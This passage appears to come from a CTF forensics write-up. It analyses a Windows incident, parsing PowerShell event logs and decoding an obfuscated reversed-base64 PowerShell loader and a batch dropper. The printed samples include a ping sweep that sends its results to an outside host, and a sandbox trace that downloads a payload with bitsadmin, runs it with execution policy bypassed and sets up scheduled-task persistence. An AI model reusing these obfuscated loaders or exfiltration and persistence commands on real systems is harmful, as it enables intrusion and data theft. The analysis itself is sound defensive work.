    context_data = None
    if event_data is not None:
        context_data = ''.join([x.text for x in event_data.findall('evt:Data', ns) if 'Eventlogs.ps1' in x.text])
        if not context_data:
            continue
    print(f"Event ID: {event_id}, Level: {level}, Time: {time_created}, Computer: {computer_name}, Data: \n{context_data}")
```

```
Event ID: 403, Level: 4, Time: 2024-02-03T07:38:01.1241509Z, Computer: DESKTOP-2R3AR22, Data: 
    NewEngineState=Stopped
    PreviousEngineState=Available

    SequenceNumber=15

    HostName=ConsoleHost
    HostVersion=5.1.17763.1
    HostId=71f90463-6c3b-4051-91a0-90ced9c1e0d7
    HostApplication=powershell -NOP -EP Bypass C:\Windows\Temp\Eventlogs.ps1
    EngineVersion=5.1.17763.1
    RunspaceId=6e0eac6c-8cae-4ab5-abb1-3ccb8b938fca
    PipelineId=
    CommandName=
    CommandType=
    ScriptName=
    CommandPath=
    CommandLine=
```

```python
from xml.etree.ElementTree import parse

ns = {'evt': 'http://schemas.microsoft.com/win/2004/08/events/event'}

tree = parse("powershell_events.xml")
root = tree.getroot()

for event in root.findall('evt:Event', ns):
    system = event.find('evt:System', ns)
    event_id = system.find('evt:EventID', ns).text
    level = system.find('evt:Level', ns).text
    time_created = system.find('evt:TimeCreated', ns).attrib['SystemTime']
    computer_name = system.find('evt:Computer', ns).text
    event_data = event.find('evt:EventData', ns)
    context_data = None
    if event_data is not None:
        context_data = '\n    - '.join([x.text for x in event_data.findall('evt:Data', ns)])
        if int(event_id) != 403 or 'Eventlogs.ps1' in context_data:
            continue
    print(f"Event ID: {event_id}, Level: {level}, Time: {time_created}, Computer: {computer_name}, Data: \n    - {context_data}")
```

```
Event ID: 403, Level: 4, Time: 2024-02-03T07:39:31.0021501Z, Computer: DESKTOP-2R3AR22, Data: 
    - Stopped
    - Available
    -   NewEngineState=Stopped
    PreviousEngineState=Available

    SequenceNumber=16

    HostName=ConsoleHost
    HostVersion=5.1.17763.1
    HostId=396fa339-8da6-4cb4-a7cb-d107df793f0c
    HostApplication=powershell -c C:\Windows\Temp\run.ps1
    EngineVersion=5.1.17763.1
    RunspaceId=b6b29e94-9ebc-48a5-948e-88b56231df27
    PipelineId=
    CommandName=
    CommandType=
    ScriptName=
    CommandPath=
    CommandLine=
```

```
E:\C\Windows\Temp>type run.ps1
$best64code = "K0AVFdEIk9Ga0VWTtAiIyFmdk8CMwADO6UjLx4CO2EjLykTMv8iOwRHdoJCIpJXVtACdzVWdxVmUiV2VtU2avZnbJpQDpkSZslmR0VHc0V3bkgyclRXeCxGbBRWYlJlO60VZslmRu8USu0WZ0NXeTtFKn5WayR3U0YTZzFmQvRlO60FdyVmdu92Qu0WZ0NXeTtFI9AichZHJK0gIlxWaGRXdwRXdvRCIvRHIkVmdhNHIzRHb1NXZyBibhN2UiACdz9GStUGdpJ3VK0gCN0nCN0HIgACIK0QZslmR0VHc0V3bkACa0FGUlxWaG1CIk5WZwBXQtASZslmRtQXdPBCfgIiLl5WasZmZvBycpBCUJRnblJnc1NGJgQ3cvhkIgACIgACIgAiCNIiLl5WasZmZvBycpBCUJRnblJnc1NGJgQ3cvhkIgQ3cvhULlRXaydFIgACIgACIgoQD7BSZzxWZg0HIgACIK0QZslmR0VHc0V3bkACa0FGUlxWaG1CIk5WZwBXQtASZslmRtQXdPBCfgIiLl5Was52bgMXagAVS05WZyJXdjRCI0N3bIJCIgACIgACIgoQDi4SZulGbu9GIzlGIQlEduVmcyV3YkACdz9GSiACdz9GStUGdpJ3VgACIgACIgAiCNsHIpwGb15GJgUmbtACdsV3clJHJoAiZpBCIgAiCNoQDlVnbpRnbvNUesRnblxWaTBibvlGdjFkcvJncF1CIxACduV3bD1CIQlEduVmcyV3YkASZtFmTyVGd1BXbvNULg42bpR3Yl5mbvNUL0NXZUBSPgQHb1NXZyRCIgACIK0gI05WZyJXdjRSKpEDIrASKn4yJoY2T4VGZulEdzFGTuAVS0JXY0NHJgwCMocmbpJHdzJWdT5CUJRnchR3ckgCJiASPgAVS05WZyJXdjRCIgACIK0wegkyKrQnblJnc1NGJgsDZuVGJgUGbtACduVmcyV3YkAyO0JXY0NHJg0DI05WZyJXdjRCKgI3bmpQDK0QXzsVKoMXZ0lnQzNXZyRGZBRXZH5SKQlEZuVGJoU2cyFGU6oTXzNXZyRGZBBVSuQXZO5SblR3c5N1Wg0DIk5WZkoQDdNzWpgyclRXeCN3clJHZkFEdldkLpAVS0JXY0NHJoU2cyFGU6oTXzNXZyRGZBBVSuQXZO5SblR3c5N1Wg0DI0JXY0NHJK0gCNICd4RnL2UzM0wkQcBXblRFXsF2YvxEXhRXYEBHcBxVZslmZvJHUyV2cVpjduVGJiASPgUGbpZEd1BHd19GJK0gI5kjLx4CO2EjLykTMiASPgAVSk5WZkoQDiEjLx4CO2EjLykTMiASPgAVS0JXY0NHJ" ;
$base64 = $best64code.ToCharArray() ; [array]::Reverse($base64) ; -join $base64 2>&1> $null ;
$LOAdCode = [System.TexT.EncOdING]::uTF8.gETStrING([SYSTeM.COnvErT]::FROmBAse64strIng("$baSE64")) ;
$PWN = "INv"+"oKE"+"-EX"+"pre"+"ssi"+"oN" ; new-alIAS -naME pWn -vALue $Pwn -foRcE ; pwN $LOAdCODe ;

E:\C\Windows\Temp>
```

```
PS E:\C\Windows\Temp> $best64code = "K0AVFdEIk9Ga0VWTtAiIyFmdk8CMwADO6UjLx4CO2EjLykTMv8iOwRHdoJCIpJXVtACdzVWdxVmUiV2VtU2avZnbJpQDpkSZslmR0VHc0V3bkgyclRXeCxGbBRWYlJlO60VZslmRu8USu0WZ0NXeTtFKn5WayR3U0YTZzFmQvRlO60FdyVmdu92Qu0WZ0NXeTtFI9AichZHJK0gIlxWaGRXdwRXdvRCIvRHIkVmdhNHIzRHb1NXZyBibhN2UiACdz9GStUGdpJ3VK0gCN0nCN0HIgACIK0QZslmR0VHc0V3bkACa0FGUlxWaG1CIk5WZwBXQtASZslmRtQXdPBCfgIiLl5WasZmZvBycpBCUJRnblJnc1NGJgQ3cvhkIgACIgACIgAiCNIiLl5WasZmZvBycpBCUJRnblJnc1NGJgQ3cvhkIgQ3cvhULlRXaydFIgACIgACIgoQD7BSZzxWZg0HIgACIK0QZslmR0VHc0V3bkACa0FGUlxWaG1CIk5WZwBXQtASZslmRtQXdPBCfgIiLl5Was52bgMXagAVS05WZyJXdjRCI0N3bIJCIgACIgACIgoQDi4SZulGbu9GIzlGIQlEduVmcyV3YkACdz9GSiACdz9GStUGdpJ3VgACIgACIgAiCNsHIpwGb15GJgUmbtACdsV3clJHJoAiZpBCIgAiCNoQDlVnbpRnbvNUesRnblxWaTBibvlGdjFkcvJncF1CIxACduV3bD1CIQlEduVmcyV3YkASZtFmTyVGd1BXbvNULg42bpR3Yl5mbvNUL0NXZUBSPgQHb1NXZyRCIgACIK0gI05WZyJXdjRSKpEDIrASKn4yJoY2T4VGZulEdzFGTuAVS0JXY0NHJgwCMocmbpJHdzJWdT5CUJRnchR3ckgCJiASPgAVS05WZyJXdjRCIgACIK0wegkyKrQnblJnc1NGJgsDZuVGJgUGbtACduVmcyV3YkAyO0JXY0NHJg0DI05WZyJXdjRCKgI3bmpQDK0QXzsVKoMXZ0lnQzNXZyRGZBRXZH5SKQlEZuVGJoU2cyFGU6oTXzNXZyRGZBBVSuQXZO5SblR3c5N1Wg0DIk5WZkoQDdNzWpgyclRXeCN3clJHZkFEdldkLpAVS0JXY0NHJoU2cyFGU6oTXzNXZyRGZBBVSuQXZO5SblR3c5N1Wg0DI0JXY0NHJK0gCNICd4RnL2UzM0wkQcBXblRFXsF2YvxEXhRXYEBHcBxVZslmZvJHUyV2cVpjduVGJiASPgUGbpZEd1BHd19GJK0gI5kjLx4CO2EjLykTMiASPgAVSk5WZkoQDiEjLx4CO2EjLykTMiASPgAVS0JXY0NHJ" ;
PS E:\C\Windows\Temp> $base64 = $best64code.ToCharArray() ; [array]::Reverse($base64) ; -join $base64 2>&1> $null ;
PS E:\C\Windows\Temp> $LOAdCode = [System.TexT.EncOdING]::uTF8.gETStrING([SYSTeM.COnvErT]::FROmBAse64strIng("$baSE64")) ;
PS E:\C\Windows\Temp> echo $LOAdCode
$startIP = "192.168.1.1"
$endIP = "192.168.1.99"
$outputFile = "$env:UserProfile\AppData\Local\Temp\BL4356.txt"

$start = [System.Net.IPAddress]::Parse($startIP).GetAddressBytes()[3]
$end = [System.Net.IPAddress]::Parse($endIP).GetAddressBytes()[3]

for ($current = $start; $current -le $end; $current++) {
    $currentIP = "$($startIP.Substring(0, $startIP.LastIndexOf('.') + 1))$current"
    $result = Test-Connection -ComputerName $currentIP -Count 1 -ErrorAction SilentlyContinue

    if ($result -ne $null) {
        Write-Host "Host $currentIP is online."
        "Host $currentIP is online." | Out-File -Append -FilePath $outputFile
    } else {
        Write-Host "Host $currentIP is offline."
        "Host $currentIP is offline." | Out-File -Append -FilePath $outputFile
    }
}

Write-Host "Scan results saved to $outputFile"
$var = [System.Convert]::ToBase64String([System.IO.File]::ReadAllBytes($outputFile))
Invoke-WebRequest -Uri "http://192.168.1.5:8000/$var" -Method GET

PS E:\C\Windows\Temp>
```

```
PS E:\C\Users\Administrator\AppData\Local\Temp> cat BL4356.txt
Host 192.168.1.1 is online.
Host 192.168.1.2 is offline.
Host 192.168.1.3 is offline.
Host 192.168.1.4 is offline.
Host 192.168.1.5 is online.
Host 192.168.1.6 is offline.
Host 192.168.1.7 is offline.
Host 192.168.1.8 is offline.
Host 192.168.1.9 is offline.
Host 192.168.1.10 is offline.
Host 192.168.1.11 is offline.
Host 192.168.1.12 is offline.
Host 192.168.1.13 is offline.
Host 192.168.1.14 is offline.
Host 192.168.1.15 is offline.
Host 192.168.1.16 is offline.
Host 192.168.1.17 is offline.
Host 192.168.1.18 is offline.
Host 192.168.1.19 is offline.
Host 192.168.1.20 is offline.
Host 192.168.1.21 is offline.
Host 192.168.1.22 is offline.
Host 192.168.1.23 is offline.
Host 192.168.1.24 is offline.
Host 192.168.1.25 is offline.
Host 192.168.1.26 is offline.
Host 192.168.1.27 is offline.
Host 192.168.1.28 is offline.
Host 192.168.1.29 is offline.
Host 192.168.1.30 is offline.
Host 192.168.1.31 is offline.
Host 192.168.1.32 is offline.
Host 192.168.1.33 is offline.
Host 192.168.1.34 is offline.
Host 192.168.1.35 is offline.
Host 192.168.1.36 is offline.
Host 192.168.1.37 is offline.
Host 192.168.1.38 is offline.
Host 192.168.1.39 is offline.
Host 192.168.1.40 is offline.
Host 192.168.1.41 is offline.
Host 192.168.1.42 is offline.
Host 192.168.1.43 is offline.
Host 192.168.1.44 is offline.
Host 192.168.1.45 is offline.
Host 192.168.1.46 is offline.
Host 192.168.1.47 is offline.
Host 192.168.1.48 is offline.
Host 192.168.1.49 is offline.
Host 192.168.1.50 is offline.
Host 192.168.1.51 is offline.
Host 192.168.1.52 is offline.
Host 192.168.1.53 is offline.
Host 192.168.1.54 is offline.
Host 192.168.1.55 is offline.
Host 192.168.1.56 is offline.
Host 192.168.1.57 is offline.
Host 192.168.1.58 is offline.
Host 192.168.1.59 is offline.
Host 192.168.1.60 is offline.
Host 192.168.1.61 is offline.
Host 192.168.1.62 is offline.
Host 192.168.1.63 is offline.
Host 192.168.1.64 is offline.
Host 192.168.1.65 is offline.
Host 192.168.1.66 is offline.
Host 192.168.1.67 is offline.
Host 192.168.1.68 is offline.
Host 192.168.1.69 is offline.
Host 192.168.1.70 is offline.
Host 192.168.1.71 is offline.
Host 192.168.1.72 is offline.
Host 192.168.1.73 is offline.
Host 192.168.1.74 is offline.
Host 192.168.1.75 is offline.
Host 192.168.1.76 is offline.
Host 192.168.1.77 is offline.
Host 192.168.1.78 is offline.
Host 192.168.1.79 is offline.
Host 192.168.1.80 is offline.
Host 192.168.1.81 is offline.
Host 192.168.1.82 is offline.
Host 192.168.1.83 is offline.
Host 192.168.1.84 is offline.
Host 192.168.1.85 is offline.
Host 192.168.1.86 is offline.
Host 192.168.1.87 is offline.
Host 192.168.1.88 is offline.
Host 192.168.1.89 is offline.
Host 192.168.1.90 is offline.
Host 192.168.1.91 is offline.
Host 192.168.1.92 is offline.
Host 192.168.1.93 is offline.
Host 192.168.1.94 is offline.
Host 192.168.1.95 is offline.
Host 192.168.1.96 is offline.
Host 192.168.1.97 is offline.
Host 192.168.1.98 is offline.
Host 192.168.1.99 is offline.
Host 192.168.1.1 is online.
Host 192.168.1.2 is offline.
Host 192.168.1.3 is offline.

PS E:\C\Users\Administrator\AppData\Local\Temp>
```

```
C:\Users\Administrator\Downloads\ctf>python
Python 3.12.1 (tags/v3.12.1:2305ca5, Dec  7 2023, 22:03:25) [MSC v.1937 64 bit (AMD64)] on win32
Type "help", "copyright", "credits" or "license" for more information.
>>> a = open("SANS SEC401.pdf.malware", "rb").read()
>>> b = a.splitlines()
>>> b[0]
b'\xff\xfe&@cls&@set "\xb9\xc3XV\xc3=MU@7cq4nGzJI8EwBRmCrsQYdxpTZWbfOgu5yA6VlKNh2eDo10FkHaXS3tv i9jLP"'
>>> chars = "\xb9\xc3XV\xc3=MU@7cq4nGzJI8EwBRmCrsQYdxpTZWbfOgu5yA6VlKNh2eDo10FkHaXS3tv i9jLP"
>>> b[1]
b'%\xb9\xc3XV\xc3:~2,1%%\xb9\xc3XV\xc3:~20,1%%\xb9\xc3XV\xc3:~44,1%%\xb9\xc3XV\xc3:~56,1%%\xb9\xc3XV\xc3:~58,1%"\x85\xa3%\xb9\xc3XV\xc3:~51,1%\xa5=%\xb9\xc3XV\xc3:~13,1%%\xb9\xc3XV\xc3:~18,1%%\xb9\xc3XV\xc3:~49,1%%\xb9\xc3XV\xc3:~24,1%%\xb9\xc3XV\xc3:~61,1%%\xb9\xc3XV\xc3:~44,1%%k\xa4\xc3gHi\xc3%%\xb9\xc3XV\xc3:~5,1%%\xb9\xc3XV\xc3:~33,1%%\xb9\xc3XV\xc3:~6,1%%\xb9\xc3XV\xc3:~51,1%%\xb9\xc3XV\xc3:~39,1%%\xb9\xc3XV\xc3:~42,1%%\xb9\xc3XV\xc3:~36,1%%\xb9\xc3XV\xc3:~38,1%%\xb9\xc3XV\xc3:~54,1%%\xb9\xc3XV\xc3:~29,1%%\xb9\xc3XV\xc3:~22,1%%\xc3\xc3\xc3I\xc3Rz%%\xb9\xc3XV\xc3:~48,1%%\xb9\xc3XV\xc3:~23,1%%\xb9\xc3XV\xc3:~32,1%%\xb9\xc3XV\xc3:~58,1%%\xb9\xc3XV\xc3:~30,1%%\xb9\xc3XV\xc3:~16,1%%\xb9\xc3XV\xc3:~40,1%%\xb9\xc3XV\xc3:~15,1%%\xb9\xc3XV\xc3:~25,1%%\xb9\xc3XV\xc3:~57,1%%\xb9\xc3XV\xc3:~27,1%%\xb9\xc3XV\xc3:~7,1%%\xb9\xc3XV\xc3:~63,1%%\xb9\xc3XV\xc3:~46,1%%\xb9\xc3XV\xc3:~41,1%%\xb9\xc3XV\xc3:~21,1%%\xb9\xc3XV\xc3:~11,1%%\xb9\xc3XV\xc3:~52,1%%\xb9\xc3XV\xc3:~60,1%%\xb9\xc3XV\xc3:~2,1%%\xb9\xc3XV\xc3:~47,1%%\xb9\xc3XV\xc3:~4,1%%\xb9\xc3XV\xc3:~59,1%%\xb9\xc3XV\xc3:~14,1%%\xb9\xc3XV\xc3:~3,1%%\xb9\xc3XV\xc3:~53,1%%\xb9\xc3XV\xc3:~45,1%%\xb9\xc3XV\xc3:~17,1%%\xb9\xc3XV\xc3:~19,1%%\xb9\xc3XV\xc3:~31,1%%\xb9\xc3XV\xc3:~26,1%%\xb9\xc3XV\xc3:~56,1%%\xb9\xc3XV\xc3:~43,1%%\xb9\xc3XV\xc3:~12,1%%\xb9\xc3XV\xc3:~9,1%%\xb9\xc3XV\xc3:~34,1%%\xb9\xc3XV\xc3:~20,1%%\xb9\xc3XV\xc3:~55,1%%\xb9\xc3XV\xc3:~50,1%%\xb9\xc3XV\xc3:~28,1%%\xb9\xc3XV\xc3:~10,1%%\xb9\xc3XV\xc3:~8,1%%\xb9\xc3XV\xc3:~1,1%%\xb9\xc3XV\xc3:~0,1%%\xb9\xc3XV\xc3:~62,1%%\xb9\xc3XV\xc3:~35,1%%\xb9\xc3XV\xc3:~37,1%"'
>>> from re import findall
>>> findall(rb'(%\xb9\xc3XV\xc3:~\d+,\d+%|[\x00-0\xff])', b[1])
[b'%\xb9\xc3XV\xc3:~2,1%', b'%\xb9\xc3XV\xc3:~20,1%', b'%\xb9\xc3XV\xc3:~44,1%', b'%\xb9\xc3XV\xc3:~56,1%', b'%\xb9\xc3XV\xc3:~58,1%', b'"', b'%\xb9\xc3XV\xc3:~51,1%', b'%\xb9\xc3XV\xc3:~13,1%', b'%\xb9\xc3XV\xc3:~18,1%', b'%\xb9\xc3XV\xc3:~49,1%', b'%\xb9\xc3XV\xc3:~24,1%', b'%\xb9\xc3XV\xc3:~61,1%', b'%\xb9\xc3XV\xc3:~44,1%', b'%', b'%', b'%\xb9\xc3XV\xc3:~5,1%', b'%\xb9\xc3XV\xc3:~33,1%', b'%\xb9\xc3XV\xc3:~6,1%', b'%\xb9\xc3XV\xc3:~51,1%', b'%\xb9\xc3XV\xc3:~39,1%', b'%\xb9\xc3XV\xc3:~42,1%', b'%\xb9\xc3XV\xc3:~36,1%', b'%\xb9\xc3XV\xc3:~38,1%', b'%\xb9\xc3XV\xc3:~54,1%', b'%\xb9\xc3XV\xc3:~29,1%', b'%\xb9\xc3XV\xc3:~22,1%', b'%', b'%', b'%\xb9\xc3XV\xc3:~48,1%', b'%\xb9\xc3XV\xc3:~23,1%', b'%\xb9\xc3XV\xc3:~32,1%', b'%\xb9\xc3XV\xc3:~58,1%', b'%\xb9\xc3XV\xc3:~30,1%', b'%\xb9\xc3XV\xc3:~16,1%', b'%\xb9\xc3XV\xc3:~40,1%', b'%\xb9\xc3XV\xc3:~15,1%', b'%\xb9\xc3XV\xc3:~25,1%', b'%\xb9\xc3XV\xc3:~57,1%', b'%\xb9\xc3XV\xc3:~27,1%', b'%\xb9\xc3XV\xc3:~7,1%', b'%\xb9\xc3XV\xc3:~63,1%', b'%\xb9\xc3XV\xc3:~46,1%', b'%\xb9\xc3XV\xc3:~41,1%', b'%\xb9\xc3XV\xc3:~21,1%', b'%\xb9\xc3XV\xc3:~11,1%', b'%\xb9\xc3XV\xc3:~52,1%', b'%\xb9\xc3XV\xc3:~60,1%', b'%\xb9\xc3XV\xc3:~2,1%', b'%\xb9\xc3XV\xc3:~47,1%', b'%\xb9\xc3XV\xc3:~4,1%', b'%\xb9\xc3XV\xc3:~59,1%', b'%\xb9\xc3XV\xc3:~14,1%', b'%\xb9\xc3XV\xc3:~3,1%', b'%\xb9\xc3XV\xc3:~53,1%', b'%\xb9\xc3XV\xc3:~45,1%', b'%\xb9\xc3XV\xc3:~17,1%', b'%\xb9\xc3XV\xc3:~19,1%', b'%\xb9\xc3XV\xc3:~31,1%', b'%\xb9\xc3XV\xc3:~26,1%', b'%\xb9\xc3XV\xc3:~56,1%', b'%\xb9\xc3XV\xc3:~43,1%', b'%\xb9\xc3XV\xc3:~12,1%', b'%\xb9\xc3XV\xc3:~9,1%', b'%\xb9\xc3XV\xc3:~34,1%', b'%\xb9\xc3XV\xc3:~20,1%', b'%\xb9\xc3XV\xc3:~55,1%', b'%\xb9\xc3XV\xc3:~50,1%', b'%\xb9\xc3XV\xc3:~28,1%', b'%\xb9\xc3XV\xc3:~10,1%', b'%\xb9\xc3XV\xc3:~8,1%', b'%\xb9\xc3XV\xc3:~1,1%', b'%\xb9\xc3XV\xc3:~0,1%', b'%\xb9\xc3XV\xc3:~62,1%', b'%\xb9\xc3XV\xc3:~35,1%', b'%\xb9\xc3XV\xc3:~37,1%', b'"']
>>> data = b""
>>> for c in _:
        if not (c.startswith(b'%') and c.endswith(b'%')) or len(c) == 1:
            data += c
            continue
...     position = int(c.split(b'~')[1].split(b',')[0].decode())
...     number = int(c.split(b',')[1].split(b'%')[0].decode())
...     data += chars[position:position + number].encode('latin-1')
...
>>> print(repr(data))
b'XwVka"Dn82C3V%%=ZMDuAfg0dR%%hmTaxJ5zrHQUvKyBqoSXN\xc3XGV1lIEpsk647WwFeYc@\xc3\xb9tbO"'
>>>
```

https://www.virustotal.com/gui/file/5790225b1bcfa692c57a0914dd78678ceef6e212fbe7042b7ddf5a06fd4ab70d
    - Popular threat label: trojan.leopard
    - Processes created
        - C:\Windows\System32\bitsadmin.exe bitsadmin /transfer Nothing /download /priority normal http://172.18.35.10:8000/amanwhogetsnorest.jpg C:\Windows\Temp\amanwhogetsnorest.jpg
        - C:\Windows\System32\cmd.exe C:\Windows\system32\cmd.exe /c ""C:\Users\user\Desktop\run.bat" "
        - C:\Windows\System32\conhost.exe C:\Windows\system32\conhost.exe 0xffffffff -ForceV1
        - C:\Windows\System32\svchost.exe -k netsvcs -p -s BITS

https://www.virustotal.com/gui/file/f11e1927a12b0bf6bc41b4ea1363b45aa8b5d194737d4bb00f537956e2725324
    - Popular threat label: trojan.
    - C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe powershell -c C:\Windows\Temp\run.ps1
    - C:\Windows\System32\cmd.exe C:\Windows\system32\cmd.exe /c ""C:\Users\user\Desktop\run.bat" "
    - C:\Windows\System32\cmd.exe cmd /c "powershell -c C:\Windows\Temp\run.ps1"
    - C:\Windows\System32\conhost.exe C:\Windows\system32\conhost.exe 0xffffffff -ForceV1

https://any.run/report/5790225b1bcfa692c57a0914dd78678ceef6e212fbe7042b7ddf5a06fd4ab70d/e11ac2a7-e7f1-45f9-829c-d8b33e85fdf7#Behavior
    - "C:\Windows\System32\cmd.exe" /C "C:\Users\admin\Desktop\SANS SEC401.pdf .cmd"
        - bitsadmin /transfer Nothing /download /priority normal http://172.18.35.10:8000/amanwhogetsnorest.jpg C:\Windows\Temp\amanwhogetsnorest.jpg
        - certutil -decode amanwhogetsnorest.jpg normal.zip 
        - cmd /c "powershell -NOP -EP Bypass C:\Windows\Temp\z.ps1"
        - powershell -NOP -EP Bypass C:\Windows\Temp\z.ps1
        - schtasks /create /sc minute /mo 3 /tn "whoisthebaba" /tr C:\Windows\Temp\run.bat /RL HIGHEST
        - timeout /t 200 /nobreak 

```
E:\C\Windows\System32\Tasks>dir /S /b
E:\C\Windows\System32\Tasks\GoogleUpdateTaskMachineCore{A4260899-4CEF-4358-AA63-3644015122E2}
E:\C\Windows\System32\Tasks\GoogleUpdateTaskMachineUA{B3887319-130B-45C6-8426-1AEDECCEC7AF}
E:\C\Windows\System32\Tasks\Microsoft
E:\C\Windows\System32\Tasks\MicrosoftEdgeUpdateTaskMachineCore{28E11962-1488-4BF1-A271-A4E2BE764F85}
E:\C\Windows\System32\Tasks\MicrosoftEdgeUpdateTaskMachineUA{49148F02-33FD-4A98-9225-D77DDE003378}
E:\C\Windows\System32\Tasks\OneDrive Reporting Task-S-1-5-21-3703689867-555221776-1578950957-500
E:\C\Windows\System32\Tasks\OneDrive Standalone Update Task-S-1-5-21-3703689867-555221776-1578950957-500
E:\C\Windows\System32\Tasks\Microsoft\Windows
E:\C\Windows\System32\Tasks\Microsoft\XblGameSave
E:\C\Windows\System32\Tasks\Microsoft\Windows\.NET Framework
E:\C\Windows\System32\Tasks\Microsoft\Windows\Active Directory Rights Management Services Client
E:\C\Windows\System32\Tasks\Microsoft\Windows\AppID
E:\C\Windows\System32\Tasks\Microsoft\Windows\Application Experience
E:\C\Windows\System32\Tasks\Microsoft\Windows\ApplicationData
E:\C\Windows\System32\Tasks\Microsoft\Windows\AppxDeploymentClient
E:\C\Windows\System32\Tasks\Microsoft\Windows\Autochk
E:\C\Windows\System32\Tasks\Microsoft\Windows\BitLocker
E:\C\Windows\System32\Tasks\Microsoft\Windows\Bluetooth
E:\C\Windows\System32\Tasks\Microsoft\Windows\BrokerInfrastructure
E:\C\Windows\System32\Tasks\Microsoft\Windows\CertificateServicesClient
E:\C\Windows\System32\Tasks\Microsoft\Windows\Chkdsk
E:\C\Windows\System32\Tasks\Microsoft\Windows\Clip
E:\C\Windows\System32\Tasks\Microsoft\Windows\CloudExperienceHost
E:\C\Windows\System32\Tasks\Microsoft\Windows\Customer Experience Improvement Program
E:\C\Windows\System32\Tasks\Microsoft\Windows\Data Integrity Scan
E:\C\Windows\System32\Tasks\Microsoft\Windows\Defrag
E:\C\Windows\System32\Tasks\Microsoft\Windows\Device Information
E:\C\Windows\System32\Tasks\Microsoft\Windows\Device Setup
E:\C\Windows\System32\Tasks\Microsoft\Windows\DeviceDirectoryClient
E:\C\Windows\System32\Tasks\Microsoft\Windows\Diagnosis
E:\C\Windows\System32\Tasks\Microsoft\Windows\DirectX
E:\C\Windows\System32\Tasks\Microsoft\Windows\DiskCleanup
E:\C\Windows\System32\Tasks\Microsoft\Windows\DiskDiagnostic
E:\C\Windows\System32\Tasks\Microsoft\Windows\DiskFootprint
E:\C\Windows\System32\Tasks\Microsoft\Windows\DUSM
E:\C\Windows\System32\Tasks\Microsoft\Windows\EDP
E:\C\Windows\System32\Tasks\Microsoft\Windows\ExploitGuard
E:\C\Windows\System32\Tasks\Microsoft\Windows\Feedback
E:\C\Windows\System32\Tasks\Microsoft\Windows\File Classification Infrastructure
E:\C\Windows\System32\Tasks\Microsoft\Windows\FileHistory
E:\C\Windows\System32\Tasks\Microsoft\Windows\Flighting
E:\C\Windows\System32\Tasks\Microsoft\Windows\HelloFace
E:\C\Windows\System32\Tasks\Microsoft\Windows\InstallService
E:\C\Windows\System32\Tasks\Microsoft\Windows\LanguageComponentsInstaller
E:\C\Windows\System32\Tasks\Microsoft\Windows\License Manager
E:\C\Windows\System32\Tasks\Microsoft\Windows\Location
E:\C\Windows\System32\Tasks\Microsoft\Windows\Maintenance
E:\C\Windows\System32\Tasks\Microsoft\Windows\Management
E:\C\Windows\System32\Tasks\Microsoft\Windows\Maps
E:\C\Windows\System32\Tasks\Microsoft\Windows\MemoryDiagnostic
E:\C\Windows\System32\Tasks\Microsoft\Windows\Mobile Broadband Accounts
E:\C\Windows\System32\Tasks\Microsoft\Windows\MUI
E:\C\Windows\System32\Tasks\Microsoft\Windows\Multimedia
E:\C\Windows\System32\Tasks\Microsoft\Windows\NetTrace
E:\C\Windows\System32\Tasks\Microsoft\Windows\NlaSvc
E:\C\Windows\System32\Tasks\Microsoft\Windows\Offline Files
E:\C\Windows\System32\Tasks\Microsoft\Windows\PI
E:\C\Windows\System32\Tasks\Microsoft\Windows\Plug and Play
E:\C\Windows\System32\Tasks\Microsoft\Windows\Power Efficiency Diagnostics
E:\C\Windows\System32\Tasks\Microsoft\Windows\Printing
E:\C\Windows\System32\Tasks\Microsoft\Windows\PushToInstall
E:\C\Windows\System32\Tasks\Microsoft\Windows\Ras
E:\C\Windows\System32\Tasks\Microsoft\Windows\RecoveryEnvironment
E:\C\Windows\System32\Tasks\Microsoft\Windows\Registry
E:\C\Windows\System32\Tasks\Microsoft\Windows\RemoteAssistance
E:\C\Windows\System32\Tasks\Microsoft\Windows\Servicing
E:\C\Windows\System32\Tasks\Microsoft\Windows\SettingSync
E:\C\Windows\System32\Tasks\Microsoft\Windows\SharedPC
E:\C\Windows\System32\Tasks\Microsoft\Windows\Shell
E:\C\Windows\System32\Tasks\Microsoft\Windows\SoftwareProtectionPlatform
E:\C\Windows\System32\Tasks\Microsoft\Windows\SpacePort
E:\C\Windows\System32\Tasks\Microsoft\Windows\Speech
E:\C\Windows\System32\Tasks\Microsoft\Windows\Storage Tiers Management
E:\C\Windows\System32\Tasks\Microsoft\Windows\Subscription
E:\C\Windows\System32\Tasks\Microsoft\Windows\Sysmain
E:\C\Windows\System32\Tasks\Microsoft\Windows\SystemRestore
E:\C\Windows\System32\Tasks\Microsoft\Windows\Task Manager
E:\C\Windows\System32\Tasks\Microsoft\Windows\TextServicesFramework
E:\C\Windows\System32\Tasks\Microsoft\Windows\Time Synchronization
E:\C\Windows\System32\Tasks\Microsoft\Windows\Time Zone
E:\C\Windows\System32\Tasks\Microsoft\Windows\TPM
E:\C\Windows\System32\Tasks\Microsoft\Windows\UNP
E:\C\Windows\System32\Tasks\Microsoft\Windows\UpdateOrchestrator
E:\C\Windows\System32\Tasks\Microsoft\Windows\UPnP
E:\C\Windows\System32\Tasks\Microsoft\Windows\USB
E:\C\Windows\System32\Tasks\Microsoft\Windows\User Profile Service
E:\C\Windows\System32\Tasks\Microsoft\Windows\WaaSMedic
E:\C\Windows\System32\Tasks\Microsoft\Windows\WCM
E:\C\Windows\System32\Tasks\Microsoft\Windows\WDI
E:\C\Windows\System32\Tasks\Microsoft\Windows\Windows Defender
E:\C\Windows\System32\Tasks\Microsoft\Windows\Windows Error Reporting
E:\C\Windows\System32\Tasks\Microsoft\Windows\Windows Filtering Platform
E:\C\Windows\System32\Tasks\Microsoft\Windows\Windows Media Sharing
E:\C\Windows\System32\Tasks\Microsoft\Windows\WindowsColorSystem
E:\C\Windows\System32\Tasks\Microsoft\Windows\WindowsUpdate
E:\C\Windows\System32\Tasks\Microsoft\Windows\Wininet
E:\C\Windows\System32\Tasks\Microsoft\Windows\WlanSvc
E:\C\Windows\System32\Tasks\Microsoft\Windows\WOF
E:\C\Windows\System32\Tasks\Microsoft\Windows\Work Folders
E:\C\Windows\System32\Tasks\Microsoft\Windows\Workplace Join
E:\C\Windows\System32\Tasks\Microsoft\Windows\WwanSvc
E:\C\Windows\System32\Tasks\Microsoft\Windows\.NET Framework\.NET Framework NGEN v4.0.30319
E:\C\Windows\System32\Tasks\Microsoft\Windows\.NET Framework\.NET Framework NGEN v4.0.30319 64
E:\C\Windows\System32\Tasks\Microsoft\Windows\.NET Framework\.NET Framework NGEN v4.0.30319 64 Critical
